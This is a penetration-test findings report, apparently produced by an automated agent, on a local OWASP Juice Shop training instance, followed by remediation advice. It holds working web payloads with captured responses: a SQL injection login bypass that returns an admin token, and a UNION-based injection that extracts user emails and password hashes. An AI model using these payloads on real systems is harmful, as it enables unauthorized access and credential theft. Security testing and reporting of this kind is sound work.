# Juice Shop Agent — Findings Report

- **Target:** `http://localhost:3000` (local, authorized training instance)
- **Planner:** heuristic
- **Run:** 2026-12-14T23:12:04.872575+00:00 → 2026-12-14T23:12:07.396696+00:00 (2.52 s)
- **Steps:** 16 / 40 budget
- **Findings:** 9 — 2 Critical, 2 High, 4 Medium, 1 Low

> Every item below is backed by a real request/response captured during the run.

## Summary

| # | Severity | Finding | CWE | Endpoint |
| - | -------- | ------- | --- | -------- |
| 1 | Critical | SQL injection authentication bypass | CWE-89 | `POST /rest/user/login` |
| 2 | Critical | SQL injection data exfiltration (user credentials) | CWE-89 | `GET /rest/products/search` |
| 3 | High | Error-based SQL injection in product search | CWE-89 | `GET /rest/products/search` |
| 4 | High | Confidential files exposed via /ftp directory listing | CWE-548 | `GET /ftp` |
| 5 | Medium | Verbose error handling leaks stack trace & SQL engine | CWE-209 | `POST /rest/user/login` |
| 6 | Medium | Admin application-configuration exposed without auth | CWE-16 | `GET /rest/admin/application-configuration` |
| 7 | Medium | Confidential file downloadable: acquisitions.md | CWE-200 | `GET /ftp/acquisitions.md` |
| 8 | Medium | Confidential file downloadable: legal.md | CWE-200 | `GET /ftp/legal.md` |
| 9 | Low | Missing/weak security response headers | CWE-693 | `GET /` |

---

## 1. SQL injection authentication bypass  

**Severity:** Critical  ·  **CWE-89**  ·  **Endpoint:** `POST /rest/user/login`

A tautology payload in the email field returned a valid JWT — the login query is string-concatenated and injectable, granting the first user (admin) without a password.

**Evidence**

```http
POST http://localhost:3000/rest/user/login

{"email": "' OR 1=1--", "password": "anything"}
```

**Response:** `200` · 14 ms

```
{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0xNCAyMzowMDoyNi44NDcgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0xNCAyMzowMDoyNi44NDcgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTcyODk5MjV9.kXKIax4MhZiRLKA42Wq-6w2FuS
```

```json
{
  "jwt_prefix": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJ\u2026"
}
```


## 2. SQL injection data exfiltration (user credentials)  

**Severity:** Critical  ·  **CWE-89**  ·  **Endpoint:** `GET /rest/products/search`

A UNION SELECT against the Users table returned 24 rows of real email addresses and MD5 password hashes through the public search endpoint — full read access to the user table with no authentication.

**Evidence**

```http
GET http://localhost:3000/rest/products/search?q=qwert%27%29%29+UNION+SELECT+1%2Cemail%2Cpassword%2C4%2C5%2C6%2C7%2C8%2C9%2C10+FROM+Users--
```

**Response:** `200` · 7 ms

```
{"status":"success","data":[{"id":1,"name":"J12934@juice-sh.op","description":"3c2abc04e4a6ea8f1327d0aae3714b7d","price":4,"deluxePrice":5,"image":6,"alternateImages":7,"createdAt":8,"updatedAt":9,"deletedAt":10},{"id":1,"name":"accountant@juice-sh.op","description":"963e10f92a70b4b463220cb4c5d636dc","price":4,"deluxePrice":5,"image":6,"alternateImages":7,"createdAt":8,"updatedAt":9,"deletedAt":10},{"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500","price":4,"deluxePrice":5,"image":6,"alternateImages":7,"createdAt":8,"updatedAt":9,"deletedAt":10},{"id":1,"name"
```

```json
{
  "sample_credentials": [
    {
      "email": "J12934@juice-sh.op",
      "password_md5": "3c2abc04e4a6ea8f1327d0aae3714b7d"
    },
    {
      "email": "accountant@juice-sh.op",
      "password_md5": "963e10f92a70b4b463220cb4c5d636dc"
    },
    {
      "email": "admin@juice-sh.op",
      "password_md5": "0192023a7bbd73250516f069df18b500"
    }
  ],
  "rows_extracted": 24
}
```


## 3. Error-based SQL injection in product search  

**Severity:** High  ·  **CWE-89**  ·  **Endpoint:** `GET /rest/products/search`

The search `q` parameter is injected into a UNION-capable SQL query: a crafted payload produced a SQLite UNION column-count error, proving the parameter reaches the database unsanitised.

**Evidence**

```http
GET http://localhost:3000/rest/products/search?q=qwert%27%29%29+UNION+SELECT+1+FROM+Users--
```

**Response:** `500` · 8 ms

```
<html>
  <head>
    <meta charset='utf-8'> 
    <title>Error: SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns</title>
    <style>* {
  margin: 0;
  padding: 0;
  outline: 0;
}

body {
  padding: 80px 100px;
  font: 13px "Helvetica Neue", "Lucida Grande", "Arial";
  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));
  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);
  background-repeat: no-repeat;
  color: #555;
  -webkit-font-smoothing: antialiased;
}
h1, h2 {
  font-size: 22px;
  color: #343434
```

```json
{
  "union_column_error": true
}
```


## 4. Confidential files exposed via /ftp directory listing  

**Severity:** High  ·  **CWE-548**  ·  **Endpoint:** `GET /ftp`

The /ftp path returned a browsable directory listing of 10 files, several clearly internal (backups, legal, incident notes), with no authentication.

**Evidence**

```http
GET http://localhost:3000/ftp
```

**Response:** `200` · 4 ms

```
<!DOCTYPE html>
<html>
  <head>
    <meta charset='utf-8'> 
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
    <title>listing directory /ftp</title>
    <style>* {
  margin: 0;
  padding: 0;
  outline: 0;
}

body {
  padding: 80px 100px;
  font: 13px "Helvetica Neue", "Lucida Grande", "Arial";
  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));
  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);
  background-repeat: no-repeat;
  color: #555;
  -webkit-font-smoothing: antialiased;
```

```json
{
  "files": [
    "acquisitions.md",
    "announcement_encrypted.md",
    "coupons_2013.md.bak",
    "eastere.gg",
    "encrypt.pyc",
    "incident-support.kdbx",
    "legal.md",
    "package-lock.json.bak",
    "package.json.bak",
    "suspicious_errors.yml"
  ]
}
```


## 5. Verbose error handling leaks stack trace & SQL engine  

**Severity:** Medium  ·  **CWE-209**  ·  **Endpoint:** `POST /rest/user/login`

A malformed input triggered an unhandled error whose response leaks the server framework, internal file paths and the SQLite engine — confirming both poor error handling and an injectable query.

**Evidence**

```http
POST http://localhost:3000/rest/user/login

{"email": "x'", "password": "x"}
```

**Response:** `500` · 9 ms

```
<html>
  <head>
    <meta charset='utf-8'> 
    <title>Error</title>
    <style>* {
  margin: 0;
  padding: 0;
  outline: 0;
}

body {
  padding: 80px 100px;
  font: 13px "Helvetica Neue", "Lucida Grande", "Arial";
  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));
  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);
  background-repeat: no-repeat;
  color: #555;
  -webkit-font-smoothing: antialiased;
}
h1, h2 {
  font-size: 22px;
  color: #343434;
}
h1 em, h2 em {
  padding: 0 5px;
  font-weight: normal;
}
h1 {
  font-size: 60px;
}
h2 {
  margi
```

```json
{
  "error_title": "Error",
  "framework": "OWASP Juice Shop (Express ^4.22.1)",
  "sql_error": null,
  "leaked_path": "/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27)",
  "sqlite_leak": true
}
```


## 6. Admin application-configuration exposed without auth  

**Severity:** Medium  ·  **CWE-16**  ·  **Endpoint:** `GET /rest/admin/application-configuration`

GET on the admin configuration endpoint returned 200 with a full config object and no authentication required.

**Evidence**

```http
GET http://localhost:3000/rest/admin/application-configuration
```

**Response:** `200` · 5 ms

```
{"config":{"server":{"port":3000,"basePath":"","baseUrl":"http://localhost:3000"},"application":{"domain":"juice-sh.op","name":"OWASP Juice Shop","logo":"JuiceShop_Logo.png","favicon":"favicon_js.ico","theme":"bluegrey-lightgreen","showVersionNumber":true,"showGitHubLinks":true,"localBackupEnabled":true,"numberOfRandomFakeUsers":0,"altcoinName":"Juicycoin","privacyContactEmail":"donotreply@owasp-juice.shop","customMetricsPrefix":"juiceshop","chatBot":{"name":"Juicy the Smart Assistant","avatar":"JuicyChatBot.png","model":"gemma4:e4b","llmMaxRetries":2,"sampleQuestions":["CHATBOT_PROMPT_RECOMME
```


## 7. Confidential file downloadable: acquisitions.md  

**Severity:** Medium  ·  **CWE-200**  ·  **Endpoint:** `GET /ftp/acquisitions.md`

Retrieved acquisitions.md from /ftp directly (909 bytes) without authentication.

**Evidence**

```http
GET http://localhost:3000/ftp/acquisitions.md
```

**Response:** `200` · 3 ms

```
# Planned Acquisitions

> This document is confidential! Do not distribute!

Our company plans to acquire several competitors within the next year.
This will have a significant stock market impact as we will elaborate in
detail in the following paragraph:

Lorem ipsum dolor sit amet, consetetur sadipscing elitr, sed diam nonumy
eirmod tempor invidunt ut labore et dolore magna aliquyam erat, sed diam
voluptua. At vero eos et accusam et justo duo dolores et ea rebum. Stet
clita kasd gubergren, no sea takimata sanctus est Lorem ipsum dolor sit
amet. Lorem ipsum dolor sit amet, consetetur sadipsci
```


## 8. Confidential file downloadable: legal.md  

**Severity:** Medium  ·  **CWE-200**  ·  **Endpoint:** `GET /ftp/legal.md`

Retrieved legal.md from /ftp directly (3047 bytes) without authentication.

**Evidence**

```http
GET http://localhost:3000/ftp/legal.md
```

**Response:** `200` · 3 ms

```
# Legal Information

Lorem ipsum dolor sit amet, consetetur sadipscing elitr, sed diam nonumy
eirmod tempor invidunt ut labore et dolore magna aliquyam erat, sed diam
voluptua. At vero eos et accusam et justo duo dolores et ea rebum. Stet
clita kasd gubergren, no sea takimata sanctus est Lorem ipsum dolor sit
amet. Lorem ipsum dolor sit amet, consetetur sadipscing elitr, sed diam
nonumy eirmod tempor invidunt ut labore et dolore magna aliquyam erat,
sed diam voluptua. At vero eos et accusam et justo duo dolores et ea
rebum. Stet clita kasd gubergren, no sea takimata sanctus est Lorem
ipsum dol
```


## 9. Missing/weak security response headers  

**Severity:** Low  ·  **CWE-693**  ·  **Endpoint:** `GET /`

No Content-Security-Policy on the main document; missing: ['Content-Security-Policy', 'Strict-Transport-Security']. Information-leaking headers present: ['X-Recruiting'].

**Evidence**

```http
GET http://localhost:3000/
```

**Response:** `200` · 4 ms

```
<!--
  ~ Copyright (c) 2014-2026 Bjoern Kimminich & the OWASP Juice Shop contributors.
  ~ SPDX-License-Identifier: MIT
  -->

<!doctype html>
<html lang="en" data-beasties-container>
<head>
  <meta charset="utf-8">
  <title>OWASP Juice Shop</title>
  <meta name="description" content="Probably the most modern and sophisticated insecure web application">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
  <style>@font-face{font-family:'VT323';
```

```json
{
  "missing_headers": [
    "Content-Security-Policy",
    "Strict-Transport-Security"
  ],
  "leaky_headers": [
    "X-Recruiting"
  ]
}
```


---

## Remediation themes

- **Parameterize every query.** The login bypass and the search exfiltration are the same root cause: user input concatenated into SQL. Use bound parameters / an ORM query builder.
- **Fail closed, quietly.** Return generic errors; never ship stack traces, file paths or the DB engine to clients.
- **Authenticate and authorize server-side.** Admin config and user collections must check a role on the server, not hide a link.
- **Don't serve the filesystem.** Remove static directory listings; keep backups and secrets out of the web root.
- **Set security headers.** Add a strict Content-Security-Policy and HSTS; drop information-leaking headers.

